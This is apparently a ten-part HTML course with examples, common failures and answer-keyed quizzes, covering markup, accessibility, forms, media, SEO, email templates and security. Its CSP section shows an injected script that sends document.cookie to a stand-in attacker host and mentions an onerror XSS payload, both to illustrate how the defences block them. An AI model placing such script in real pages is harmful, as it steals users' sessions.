@@ 1 Document structure and DOCTYPE
== why
An HTML file is parsed into a tree (the DOM) by rules the browser applies even to broken input. `<!DOCTYPE html>` at the top selects standards mode; without it the browser falls back to quirks mode and imitates layout bugs from the 1990s. `<head>` holds information about the page, `<body>` holds what is shown. Every other front-end skill builds on this tree, because CSS selectors and scripts both work against what the parser produced.

```mermaid
flowchart TD
  d["document"] --> h["html lang"] --> he["head: meta, title"]
  h --> b["body: visible content"]
```
== concepts
- **DOCTYPE** — the short declaration `<!DOCTYPE html>` that switches on standards mode. It is not a tag and has no closing form.
- **Character encoding** — `<meta charset="utf-8">` tells the parser how to turn bytes into text. It must appear within the first 1024 bytes.
- **Viewport meta** — `width=device-width, initial-scale=1` makes a phone lay the page out at its own width instead of a wide virtual desktop.
- **lang attribute** — `<html lang="en">` sets the language used by screen reader pronunciation, hyphenation and translation tools.
- **Implied elements** — the parser creates `html`, `head` and `body` when you omit them, and moves stray content where its rules say it belongs.
== example
Save a minimal page and ask the browser which mode it chose.

```html
<!DOCTYPE html>
<html lang="en">
  <head>
    <meta charset="utf-8">
    <meta name="viewport" content="width=device-width, initial-scale=1">
    <title>Order status</title>
  </head>
  <body><p>Shipped</p></body>
</html>
```

```
> document.compatMode
'CSS1Compat'
> document.characterSet
'UTF-8'
```

`CSS1Compat` means standards mode; `BackCompat` would mean the DOCTYPE is missing or preceded by something that spoiled it.
== fail
**1. Accented letters show as `Ã©`.**

The file is saved as UTF-8 but decoded as a legacy Windows encoding. Add the charset meta first inside `head`, and check the server's `Content-Type` header, which overrides the meta tag.

**2. Box sizes differ from every other page on the site.**

The template emits an error message or old comment-based wrapper before the DOCTYPE, or omits it, so the page runs in quirks mode. Make the declaration the first thing in the response and recheck `document.compatMode`.

**3. A `<div>` written inside a `<p>` appears outside it in the inspector.**

A paragraph is closed automatically when a block such as `div` starts. Use a `div` as the outer container, and validate the markup to find similar repairs the parser made silently.
== real
Teams keep one base template that owns the DOCTYPE, charset, viewport and `lang`, so individual page authors cannot get them wrong. An HTML validator in the pipeline catches parser repairs before they become styling bugs.
== quiz
? What does `<!DOCTYPE html>` change in a browser?
+ It selects standards mode rendering
- It downloads the HTML specification
- It sets the character encoding
= Without it the browser uses quirks mode.
? Which value of `document.compatMode` indicates quirks mode?
+ BackCompat
- CSS1Compat
- Quirks
= `CSS1Compat` is reported in standards mode.
? Where should the charset declaration go?
+ At the start of head, within the first 1024 bytes
- At the end of body
- In a comment before the DOCTYPE
= The parser needs the encoding before it decodes the rest.

@@ 2 Semantic elements and accessibility
== why
Elements such as `nav`, `main`, `button` and `h2` carry meaning that screen readers, keyboards and search engines use. Browsers build an accessibility tree from that meaning: each node has a role, a name and a state. A clickable `div` looks right but has no role, cannot be focused and ignores the Enter key. Choosing the right element costs nothing at the time of writing, while retrofitting meaning into a finished interface is slow and easy to get wrong.
== concepts
- **Landmarks** — `header`, `nav`, `main`, `aside` and `footer` let screen reader users jump between page regions.
- **Heading outline** — `h1` to `h6` form the table of contents people navigate by. Pick the level by structure, not by font size.
- **Native controls** — `button` and `a href` come with focus, keyboard activation and a role at no cost.
- **Accessible name** — the text announced for a control, taken from its content, a `label`, `alt` or `aria-label`.
- **ARIA** — attributes that change what is announced but add no behaviour. Use them only where no native element does the job.
== example
Compare a fake button with a real one in a page with landmarks.

```html
<nav aria-label="Primary"><a href="/orders">Orders</a></nav>
<main>
  <h1>Orders</h1>
  <div class="btn" onclick="exportCsv()">Export</div>
  <button type="button" onclick="exportCsv()">Export</button>
  <img src="chart.png" alt="Orders rose from 40 in May to 90 in June">
</main>
```

```
Chrome DevTools > Elements > Accessibility pane
div.btn   role: generic   focusable: (not listed)
button    role: button    name: "Export"   focusable: true
```

Only the second control can be reached with Tab and pressed with Enter or Space.
== fail
**1. Keyboard users cannot open the menu.**

The trigger is a `div` with a click handler. Replace it with `button type="button"` and set `aria-expanded` to match whether the menu is open; adding `tabindex` alone still leaves you to reimplement both keys.

**2. A screen reader says "button" with no name.**

The button contains only an icon. Add `aria-label="Delete order"` to the button, or visually hidden text inside it, and mark the icon `aria-hidden="true"`.

**3. The screen reader reads an image's file name.**

The `img` has no `alt`. Write what the image tells the reader, or use `alt=""` when it is pure decoration so it is skipped.
== real
Accessibility reviews start by tabbing through a page without a mouse and listing its headings and landmarks. Automated checkers such as axe or Lighthouse run in CI, but they find only part of the problems, so manual passes remain.
== quiz
? Why prefer `button` over a clickable `div`?
+ It is focusable and keyboard operable with a button role
- It renders faster
- It can hold more text
= Native controls carry behaviour as well as meaning.
? What `alt` suits a purely decorative image?
+ An empty string
- The word "image"
- No alt attribute at all
= `alt=""` tells assistive technology to skip it.
? What does adding `role="button"` to a `span` give you?
+ The announced role only, with no focus or key handling
- Full button behaviour
- Automatic form submission
= ARIA changes semantics, not behaviour.

@@ 3 Forms, inputs, and validation
== why
A form collects values and sends them with an HTTP request, even with no JavaScript. Input types bring the right keyboard on phones and built-in constraint checks. Those checks help the user but protect nothing: anyone can send a request directly, so the server validates again. Well-built forms are how users sign up, pay and search, so a small markup mistake here has a direct effect on the business.

```mermaid
flowchart LR
  u["user input"] --> c["browser constraints"] --> r["request: name=value"] --> s["server validation"]
```
== concepts
- **name attribute** — the key under which a control's value is submitted. A control without a `name` is not sent.
- **Label** — `<label for="id">` gives the field an accessible name and makes the text clickable.
- **Constraint attributes** — `required`, `minlength`, `maxlength`, `min`, `max` and `pattern` are checked before submission.
- **method** — `get` puts values in the URL, suited to searches; `post` puts them in the request body.
- **autocomplete** — tokens such as `email`, `current-password` or `one-time-code` let browsers and password managers fill fields correctly.
== example
A signup form that the browser can check by itself.

```html
<form action="/signup" method="post">
  <label for="email">Email</label>
  <input id="email" name="email" type="email" autocomplete="email" required>
  <label for="qty">Seats (1-10)</label>
  <input id="qty" name="seats" type="number" min="1" max="10" value="1">
  <button>Create account</button>
</form>
```

```
POST /signup HTTP/1.1
Content-Type: application/x-www-form-urlencoded

email=ana%40example.com&seats=3
```

The keys come from `name`, not `id`, and `@` is percent-encoded in the body.
== fail
**1. A field never reaches the server.**

It has an `id` but no `name`, or it is `disabled`, and both cases are left out of the submission. Add `name`; use `readonly` instead of `disabled` when a text value must be shown unchanged and still sent.

**2. Clicking "Cancel" inside the form submits it.**

A `button` in a form defaults to `type="submit"`. Give every non-submitting button `type="button"`.

**3. Bad values arrive despite `required` and `pattern`.**

The request came from a script, an old client or an edited page, or the form uses `novalidate`. Treat browser validation as a convenience and repeat every rule in the server code.
== real
Product teams start with a plain working form and layer JavaScript on top for inline messages. Support tickets about "cannot sign up" are often traced to an over-strict `pattern` that rejects valid names or addresses.
== quiz
? Which attribute decides the key in the submitted data?
+ name
- id
- for
= `id` is for the page; `name` is for the request.
? What is the default type of a `button` inside a form?
+ submit
- button
- reset
= That is why helper buttons need an explicit type.
? Why validate on the server too?
+ Requests can be sent without using the form
- Browsers ignore `required`
- HTML cannot check email syntax
= Client-side rules can be bypassed.

@@ 4 Tables and structured data
== why
A table is for data that has rows and columns, where each value is understood through its headers. Correct markup lets a screen reader announce "June, Revenue, 90" instead of a bare number. Tables are the wrong tool for page layout, which CSS handles. The same structure also lets people copy the data into a spreadsheet and lets printed reports keep their headings on every page.
== concepts
- **caption** — the table's visible title and accessible name, placed directly after the opening `table` tag.
- **th and scope** — header cells; `scope="col"` or `scope="row"` states which cells each one describes.
- **thead, tbody, tfoot** — group rows. Browsers can repeat `thead` and `tfoot` on printed pages.
- **colspan and rowspan** — let one cell cover several columns or rows; every row must still add up to the same width.
- **Implicit tbody** — the parser inserts a `tbody` around bare rows, which affects child selectors and DOM scripts.
== example
A small revenue table with both kinds of header.

```html
<table>
  <caption>Revenue by month (USD thousands)</caption>
  <thead><tr><th scope="col">Month</th><th scope="col">Revenue</th></tr></thead>
  <tbody>
    <tr><th scope="row">May</th><td>40</td></tr>
    <tr><th scope="row">June</th><td>90</td></tr>
  </tbody>
</table>
```

```
> document.querySelector('table').rows.length
3
> document.querySelector('tbody').rows[1].cells[0].textContent
'June'
```

`rows` counts the header row too, while `tbody.rows` counts only the data rows.
== fail
**1. Cells drift into the wrong column.**

A `rowspan` or `colspan` makes one row wider or narrower than the others. Count the covered slots row by row, and remove the cell that a span above already occupies.

**2. The selector `table > tr` matches nothing.**

The rows are children of the `tbody` the parser added. Select `table tr` or `tbody > tr`.

**3. A wide table forces the whole phone page to scroll sideways.**

Columns cannot shrink below their content. Wrap the table in a `div` with `overflow-x: auto`, give the wrapper `tabindex="0"` and a label so keyboard users can scroll it, and keep the table markup intact.
== real
Reporting screens and invoices rely on proper headers so exports, print output and assistive technology stay correct. Developers often generate the rows from a template and test with long values and empty result sets.
== quiz
? What does `scope="row"` on a `th` mean?
+ It heads the cells in its row
- It spans the whole row
- It sorts the row
= Scope links a header to the cells it describes.
? Where does `caption` belong?
+ Immediately after the opening table tag
- After the closing table tag
- Inside the first td
= It must be the table's first child.
? Why can `table > tr` fail to match?
+ The parser inserts a tbody between them
- tr is not selectable
- Tables ignore CSS
= The child combinator requires a direct parent.

@@ 5 Media, audio, and video
== why
`img`, `picture`, `video` and `audio` put media in a page natively. Choosing the file is half the work: a phone should not download a desktop-sized photo, and playback must respect autoplay rules. Declaring dimensions lets the browser reserve space before the file arrives, so text does not jump. Video and images are usually the heaviest part of a page, so these choices decide much of how fast it feels on a phone.
== concepts
- **srcset and sizes** — list image files with their widths and the layout width, and the browser picks one to fit the screen density.
- **picture** — offers different formats or crops through `source` elements, with an `img` as the fallback.
- **loading="lazy"** — defers offscreen images and iframes. Do not put it on the main image at the top.
- **track** — adds WebVTT captions or subtitles to a video.
- **Autoplay policy** — browsers generally block autoplay with sound, so background video needs `muted`, and `playsinline` on iOS.
== example
A responsive hero image followed by a captioned video.

```html
<img src="hero-800.jpg" width="800" height="450" alt="Warehouse floor"
     srcset="hero-400.jpg 400w, hero-800.jpg 800w, hero-1600.jpg 1600w"
     sizes="(max-width: 600px) 100vw, 800px">
<video controls width="640" height="360" poster="intro.jpg">
  <source src="intro.webm" type="video/webm">
  <source src="intro.mp4" type="video/mp4">
  <track kind="captions" src="intro.en.vtt" srclang="en" label="English" default>
</video>
```

```
> document.querySelector('img').currentSrc
'https://shop.example/hero-800.jpg'
```

`currentSrc` shows the file actually chosen; it varies with window width, pixel density and cache.
== fail
**1. The page jumps as images load.**

No dimensions are given, so the browser allots zero height until the file arrives. Set `width` and `height` to the file's proportions and keep `height: auto` in CSS.

**2. `play()` rejects with `NotAllowedError`.**

The script started audible playback without a user action. Start muted, or call `play()` from a click handler and handle the rejected promise.

**3. The video will not seek, or does not start in Safari.**

The server ignores `Range` requests and always returns the whole file. Serve media from a server or CDN that answers `206 Partial Content`, and check with `curl -I -H "Range: bytes=0-1"` on the file URL.
== real
Image pipelines usually generate several widths and modern formats at upload time, and templates emit the `srcset`. Captions are a legal accessibility requirement for much published video, so they are part of the publishing checklist.
== quiz
? What do `width` and `height` attributes on `img` prevent?
+ Layout shift while the image loads
- Image caching
- Lazy loading
= The browser derives the aspect ratio and reserves space.
? Which attribute usually lets a video autoplay?
+ muted
- preload
- poster
= Audible autoplay is generally blocked.
? Which element supplies captions?
+ track
- source
- figcaption
= `track kind="captions"` points to a WebVTT file.

@@ 6 Meta tags and SEO basics
== why
The `head` tells search engines and social sites what a page is. The `title` and meta description often become the search result text, a canonical link names the preferred URL among duplicates, and robots directives control indexing. None of these guarantees ranking; they remove confusion about content you already have. A missing or duplicated tag rarely shows on screen, which is why these mistakes often go unnoticed until search traffic or link previews suffer.
== concepts
- **title** — unique per page; used for the tab, bookmarks and usually the search result headline.
- **Meta description** — a summary that search engines may show as the snippet, or replace with page text.
- **Canonical link** — `rel="canonical"` suggests which URL should be indexed when several show the same content.
- **robots meta** — `noindex` keeps a page out of results. The crawler must be allowed to fetch the page to see it.
- **Open Graph** — `og:title`, `og:image` and similar properties shape the preview card when a link is shared.
== example
The head of a product page, then a check of what the server really sends.

```html
<title>Steel Bottle 750 ml | Acme Shop</title>
<meta name="description" content="Insulated 750 ml steel bottle, keeps drinks cold for 24 hours.">
<link rel="canonical" href="https://shop.example/bottle-750">
<meta property="og:image" content="https://shop.example/img/bottle.jpg">
```

```bash
$ curl -s "https://shop.example/bottle-750?ref=mail" | grep -i canonical
<link rel="canonical" href="https://shop.example/bottle-750">
$ curl -sI https://staging.shop.example/ | grep -i x-robots-tag
x-robots-tag: noindex
```

The tracking URL points back to the clean one, and staging is excluded through a response header.
== fail
**1. The live site vanished from search after a release.**

A `noindex` tag meant for staging shipped to production. Drive the directive from the environment configuration and add a release check that fetches key pages and fails if it is present.

**2. A page blocked in `robots.txt` still appears in results.**

Blocking crawling hides the page's `noindex` from the crawler, while links elsewhere keep the URL known. Allow the crawl and serve `noindex`, or require authentication.

**3. Shared links show no image.**

`og:image` is a relative path or sits behind a login. Use an absolute, publicly fetchable URL, then re-scrape with the social site's preview tool because cards are cached.
== real
SEO work in engineering is mostly hygiene: templated titles, one canonical per page, a sitemap, and monitoring in the search engine's webmaster console. Client-rendered sites are checked to confirm the crawler receives the content.
== quiz
? What does a canonical link express?
+ The preferred URL for duplicate content
- The page's language
- A redirect the browser follows
= It is a hint to search engines, not a redirect.
? How do you keep a reachable page out of search results?
+ Serve noindex and let it be crawled
- Block it in robots.txt and add nothing else
- Remove its title
= The crawler has to see the directive.
? Which tags shape social preview cards?
+ Open Graph properties
- The viewport meta
- The charset meta
= Social sites read `og:` metadata.

@@ 7 Microdata and schema.org
== why
Schema.org is a shared vocabulary that states facts in machine-readable form: this string is a product name, that number is its price. Search engines can use it for rich results. It can be written as microdata attributes on visible HTML, or as a JSON-LD script, which Google recommends. The markup does not change what visitors see, so it has to be checked with testing tools rather than by looking at the page.
== concepts
- **itemscope and itemtype** — start an item and name its type, such as `https://schema.org/Product`.
- **itemprop** — marks a property of the enclosing item; its value comes from text or from an attribute such as `content` or `href`.
- **JSON-LD** — the same facts as a JSON block in `<script type="application/ld+json">`, separate from the layout.
- **Required properties** — each rich result type has its own list; valid schema.org markup alone may not qualify.
- **Eligibility** — correct markup makes a feature possible, never guaranteed.
== example
The same product described both ways.

```html
<div itemscope itemtype="https://schema.org/Product">
  <h1 itemprop="name">Trail Lamp</h1>
  <div itemprop="offers" itemscope itemtype="https://schema.org/Offer">
    <span itemprop="price" content="29.00">$29</span>
    <meta itemprop="priceCurrency" content="USD">
  </div>
</div>
<script type="application/ld+json">
{"@context":"https://schema.org","@type":"Product","name":"Trail Lamp",
 "offers":{"@type":"Offer","price":"29.00","priceCurrency":"USD"}}
</script>
```

```
> JSON.parse(document.querySelector('[type="application/ld+json"]').textContent).offers.price
'29.00'
```

Use one of the two forms in a real page; both appear here to compare them.
== fail
**1. The testing tool reports no items.**

The JSON has a trailing comma or a comment, so the whole block is discarded. Generate it with a JSON serializer rather than string concatenation.

**2. The price lands on the product instead of the offer.**

The nested element has `itemprop="offers"` but lacks `itemscope` and `itemtype`, or `itemprop="price"` sits outside it. Nest the property inside an element that opens the `Offer` item.

**3. Rich results are removed although the markup validates.**

The structured data claims ratings or prices that visitors cannot see on the page, which breaks search engine policy. Mark up only what the page shows and keep both in sync from one data source.
== real
E-commerce, events, recipes and job boards emit structured data from the same records that render the page. Teams watch the enhancement reports in Search Console after template changes.
== quiz
? What does `itemscope` do?
+ Starts a new item that properties attach to
- Restricts CSS to an element
- Hides the element
= `itemtype` then names what kind of item it is.
? Which format does Google recommend for structured data?
+ JSON-LD
- XML sitemaps
- Meta keywords
= It stays separate from the visible markup.
? Does valid markup guarantee a rich result?
+ No, it only makes the page eligible
- Yes, always
- Only for microdata
= The search engine decides what to show.

@@ 8 Email HTML constraints
== why
Email clients are not browsers. They remove scripts, many rewrite or ignore styles, and classic Outlook on Windows renders with Microsoft Word's engine. Layout that works everywhere therefore still uses presentation tables and inline styles. Every message should carry a plain-text part too. A message cannot be patched after it is sent, so each template is tested across the clients your recipients actually use before release.
== concepts
- **Inline styles** — `style` attributes on each element survive clients that drop or rewrite `style` blocks.
- **Presentation tables** — tables used for columns, marked `role="presentation"` so they are not read as data.
- **multipart/alternative** — one message holding both a text and an HTML version; the client chooses.
- **Image blocking** — recipients may see no images at first, so `alt` text and real text must carry the message.
- **Size limit** — Gmail clips very large HTML messages and hides the rest behind a "View entire message" link.
== example
A button that does not depend on modern layout.

```html
<table role="presentation" cellpadding="0" cellspacing="0" border="0">
  <tr>
    <td bgcolor="#1a56db" style="padding:12px 24px;">
      <a href="https://shop.example/track/881"
         style="color:#ffffff;font-family:Arial,sans-serif;text-decoration:none;">
        Track your order</a>
    </td>
  </tr>
</table>
```

```bash
$ grep -ci "<script" receipt.html
0
$ wc -c < receipt.html
   18342
```

The check confirms there is no script and the markup is small; the remaining test is opening it in the target clients.
== fail
**1. Columns collapse or gaps appear in Outlook.**

The layout uses flexbox, grid or `div` widths that the Word engine does not support. Build the structure with nested tables and fixed `width` attributes, and test in classic Outlook.

**2. The bottom of a newsletter, including the unsubscribe link, is hidden in Gmail.**

The HTML is too large and was clipped. Trim repeated inline markup, move long content to the web and recheck the byte size after the sending tool adds tracking.

**3. An all-image email appears blank.**

Images are blocked until the reader allows them. Put the offer and the call to action in live text, and give each image useful `alt` text and dimensions.
== real
Companies keep a few tested templates, often written in a generator such as MJML, and preview them across clients before a campaign. Transactional mail is kept plain so receipts arrive readable and are less likely to be flagged.
== quiz
? Why are tables still common in email layout?
+ Some clients do not support modern CSS layout
- Tables load images faster
- Email forbids div elements
= Classic Outlook is the usual constraint.
? What happens to JavaScript in email?
+ Clients strip or block it
- It runs after the reader scrolls
- It runs only in mobile clients
= Interactivity has to happen on a linked web page.
? What is `multipart/alternative` for?
+ Offering text and HTML versions of one message
- Attaching several files
- Encrypting the body
= The client picks the version it can display.

@@ 9 Security (CSP, sanitization)
== why
HTML injection happens when user text is treated as markup, letting an attacker run script in your users' session. The defence has layers: escape output for its context, sanitize any HTML you must accept, and send a Content Security Policy that limits what can run if something slips through. Comments, profile fields, product reviews and URL parameters are all places where an outsider controls text that your page later displays.

```mermaid
flowchart LR
  in["untrusted text"] --> e["escape or sanitize"] --> p["page"] --> c["CSP blocks what remains"]
```
== concepts
- **Escaping** — turning `<`, `>`, `&` and quotes into entities so they display instead of parsing.
- **Sanitizing** — parsing submitted HTML and keeping only allowed elements and attributes, with a maintained library such as DOMPurify.
- **Content Security Policy** — a response header naming which sources of script, style and frames are allowed.
- **Nonce** — a random value, new on each response, that marks the inline scripts you intended to run.
- **sandbox and rel** — `sandbox` restricts an iframe; `rel="noopener"` stops a new tab reaching its opener, and current browsers apply it to `target="_blank"` by default.
== example
A nonce-based policy and what it does to an injected script.

```
Content-Security-Policy: script-src 'nonce-r4nd0mPerResponse' 'strict-dynamic'; object-src 'none'; base-uri 'none'
```

```html
<script nonce="r4nd0mPerResponse" src="/app.js"></script>
<script>fetch('https://evil.example/?c=' + document.cookie)</script>
```

```
Console: Refused to execute inline script because it violates the following
Content Security Policy directive: "script-src 'nonce-r4nd0mPerResponse' 'strict-dynamic'".
```

The injected block has no nonce, so it never runs; browser wording of the message varies by version.
== fail
**1. A comment containing `<img src=x onerror=...>` executes.**

The template inserted the value as raw HTML. Use the template engine's default escaping, or sanitize first if formatting is allowed; filtering out the word "script" does not help, because event handlers need no script tag.

**2. The new CSP breaks the site's own pages.**

Inline handlers such as `onclick="..."` and unlisted third parties are blocked. Roll out with `Content-Security-Policy-Report-Only`, fix the reported violations, then enforce.

**3. A CSP is present but injected scripts still run.**

It allows `'unsafe-inline'` or broad hosts in `script-src`. Move to per-response nonces or hashes and remove the wildcard sources.
== real
Security reviews search templates for every place raw output is enabled and require a reason for each. Violation reports from the policy are collected to spot both attacks and broken releases.
== quiz
? What should a CSP nonce be?
+ Unpredictable and new for every response
- A fixed build number
- The user's ID
= A reused nonce can be copied into injected markup.
? Which header tests a policy without blocking?
+ Content-Security-Policy-Report-Only
- X-Content-Type-Options
- Strict-Transport-Security
= Violations are reported but allowed.
? You must accept formatted comments. What do you do?
+ Sanitize with a maintained allowlist library
- Delete the word "script" with a regex
- Trust logged-in users
= Allowlisting elements and attributes is the reliable method.

@@ 10 Enterprise content standards
== why
When many teams and editors publish to one site, markup drifts: skipped headings, unlabelled controls, inconsistent metadata. A content standard writes down what every page must do and checks it automatically. It usually cites a public benchmark such as WCAG 2.2 level AA, so "accessible" has a testable meaning. The standard also tells a new contributor what "done" means, which shortens reviews and stops the same defects returning with each release.
== concepts
- **Base templates** — shared layouts that supply the head, landmarks and legal footer so authors write only content.
- **HTML validation** — a checker such as `html-validate` or the W3C Nu validator that reports invalid nesting and duplicate IDs.
- **Accessibility target** — a named WCAG version and level that releases are measured against.
- **Editorial rules** — plain requirements for headings, link text, `alt` text and language marking.
- **Exception register** — recorded deviations with an owner and an end date, so temporary gaps do not become permanent.
== example
A validation gate run over the built pages.

```bash
$ npx html-validate "dist/**/*.html"
```

```
dist/help.html
  14:5  error  <img> is missing required "alt" attribute  wcag/h37
  22:9  error  Duplicate ID "faq"                        no-dup-id

✖ 2 problems (2 errors, 0 warnings)
```

Each line gives position, problem and rule name; the non-zero exit status stops the pipeline. Exact layout depends on the formatter version.
== fail
**1. Two components on one page share an ID and a label focuses the wrong field.**

Each component hardcodes `id="email"`. Generate unique IDs per instance and keep the duplicate-ID rule enabled on assembled pages, not only on single components.

**2. The checker is switched off because it reports thousands of errors.**

It was turned on against old content all at once. Record a baseline, fail only on new violations, and schedule the old ones by page traffic.

**3. Editors paste from a word processor and styling breaks.**

The rich text field keeps foreign classes and inline styles. Configure the CMS editor to an allowed set of elements and clean content on save.
== real
A web platform team owns the templates and the lint configuration, while content teams own the words. Audits sample key journeys on a schedule, because a passing validator does not show that a task can be completed.
== quiz
? Why name a WCAG version and level?
+ It makes the requirement testable
- It improves page speed
- It replaces code review
= A benchmark turns a wish into criteria.
? How do you introduce linting on a large old site?
+ Baseline existing errors and block new ones
- Fail every build until all are fixed
- Lint only the home page forever
= Progress is kept without stopping all releases.
? Why can duplicate IDs matter to users?
+ Labels and ARIA references resolve to the wrong element
- The browser refuses to load the page
- CSS stops working entirely
= References by ID take the first match.
